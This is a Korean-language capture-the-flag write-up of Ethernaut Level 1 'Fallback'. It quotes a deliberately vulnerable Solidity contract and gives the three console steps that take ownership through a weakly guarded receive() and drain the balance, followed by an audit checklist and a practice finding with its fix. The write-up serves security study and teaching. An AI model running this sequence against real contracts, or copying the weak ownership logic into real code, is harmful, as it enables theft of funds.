# Ethernaut Level 1: Fallback

> 한 줄 요약: **권한을 바꾸는 중요한 일을 "숨은 입구"인 `receive()`가 약한 조건으로 하고 있다.**

## 목표
1. 컨트랙트의 owner 되기 (`await contract.owner() === player`)
2. 컨트랙트 금고 잔액 0 만들기 (`await getBalance(contract.address)` → `'0'`)

## 코드 (핵심)
```solidity
constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
}

function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if (contributions[msg.sender] > contributions[owner]) {
        owner = msg.sender;
    }
}

function withdraw() public onlyOwner {
    payable(owner).transfer(address(this).balance);
}

receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
}
```

## 생각 순서 (내가 푼 과정)
**1. owner가 바뀌는 곳은 어디어디?**

| 위치 | 조건 | 비용 |
|---|---|---|
| constructor | 배포할 때 한 번 | 이미 지나감 |
| `contribute()` | 내 기여금 > owner의 1000 ETH, 한 번에 0.001 미만 | 100만 번 넘게 보내야 함 |
| `receive()` | `msg.value > 0` + `contributions[나] > 0` | **거의 공짜** ✅ |

**2. receive의 조건을 만족하려면?**
- `msg.value > 0`: 0원 빈 봉투면 receive는 실행되지만 여기서 막힘
- `contributions[나] > 0`: 처음엔 0 → **contribute로 먼저 조금 넣는다** (처음에 이 조건을 놓쳤음)

## 풀이 (콘솔)
```js
// 1) 함수를 부르며 돈 보내기 (ABI 안) → 기여금 > 0
await contract.contribute({ value: toWei("0.0001") })
(await contract.getContribution()).toString()   // BN 객체라 toString

// 2) 함수 없이 돈만 보내기 (ABI 밖, 빈 calldata) → receive → owner = 나
await contract.sendTransaction({ value: toWei("0.0001") })
await contract.owner() === player               // true

// 3) 금고 비우기
await contract.withdraw()
await getBalance(contract.address)              // '0'
```
→ Submit instance ✅ (2026-12-10, 로컬)

## 오늘 배운 receive/fallback과의 연결
- `sendTransaction({value})`는 data가 **빈 봉투** → receive 실행 (FallbackTest 실험 A)
- 0원이어도 receive는 실행되지만(실험 C) 여기선 `require(msg.value > 0)`에 막힌다

## 감사 체크
- [ ] receive/fallback 안에서 **권한(owner, role)을 바꾸지 않나?**
- [ ] 권한을 바꾸는 경로가 여러 개면 **가장 싼 경로**의 조건이 충분히 강한가?
- [ ] `transfer`(2300 가스) 사용: owner가 컨트랙트면 출금 실패 가능 (Gas/Low)

## 리포트 (연습)
> **[High] `receive()`의 약한 조건 때문에 누구나 owner를 탈취하고 자금을 전부 인출할 수 있다**
>
> `receive()`는 호출자의 기여금이 0보다 크기만 하면 `owner`를 호출자로 바꾼다. 공격자는 0.0001 ETH로 `contribute()`를 호출해 기여금을 만든 뒤, calldata 없이 ETH를 보내 `receive()`를 실행하여 owner가 된다. 이후 `withdraw()`로 컨트랙트 잔액 전부를 가져갈 수 있다.
>
> 해결: `receive()`에서 owner 변경 로직 제거. 소유권 이전은 현재 owner만 호출할 수 있는 별도 함수로.

## 다음에 할 것
- [ ] 같은 공격을 **Foundry 테스트(PoC)**로 다시 쓰기 (`vm.prank`, `vm.deal`, `assertEq`)
